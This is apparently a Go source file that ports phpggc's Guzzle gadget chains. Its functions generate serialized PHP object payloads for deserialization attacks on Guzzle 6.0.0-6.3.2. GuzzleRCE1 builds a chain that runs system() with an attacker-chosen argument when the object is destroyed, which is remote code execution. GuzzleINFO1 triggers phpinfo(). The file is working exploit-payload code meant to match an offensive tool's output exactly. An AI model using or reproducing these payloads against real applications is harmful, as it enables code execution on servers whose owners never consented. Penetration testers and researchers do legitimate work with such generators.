package php

// This file ports the gadget chains in phpggc/gadgetchains/Guzzle/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// GuzzleRCE1 builds the Guzzle 6.0.0-6.3.2 chain by cfreal:
// FnStream::__destruct fires close() -> HandlerStack::resolve which
// resolves to system(parameter). Vector: __destruct.
func GuzzleRCE1(function, parameter string) []byte {
	handlerStack := Object(
		"GuzzleHttp\\HandlerStack",
		Priv("GuzzleHttp\\HandlerStack", "handler", Str(parameter)),
		Priv("GuzzleHttp\\HandlerStack", "stack", ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), Str(function)))),
		)),
		Priv("GuzzleHttp\\HandlerStack", "cached", Bool(false)),
	)

	return Dump(Object(
		"GuzzleHttp\\Psr7\\FnStream",
		Priv("GuzzleHttp\\Psr7\\FnStream", "methods", ArrayOf(
			Entry(Str("close"), ArrayOf(
				Entry(Int(0), handlerStack),
				Entry(Int(1), Str("resolve")),
			)),
		)),
		Pub("_fn_close", ArrayOf(
			Entry(Int(0), Ref(4)),
			Entry(Int(1), Str("resolve")),
		)),
	))
}

// GuzzleINFO1 builds the Guzzle 6.0.0-6.3.2 PHPInfo chain by cfreal:
// FnStream::__destruct fires phpinfo() via the _fn_close hook. No
// parameters; the chain is fixed-shape.
func GuzzleINFO1() []byte {
	return Dump(Object(
		"GuzzleHttp\\Psr7\\FnStream",
		Pub("_fn_close", Str("phpinfo")),
	))
}
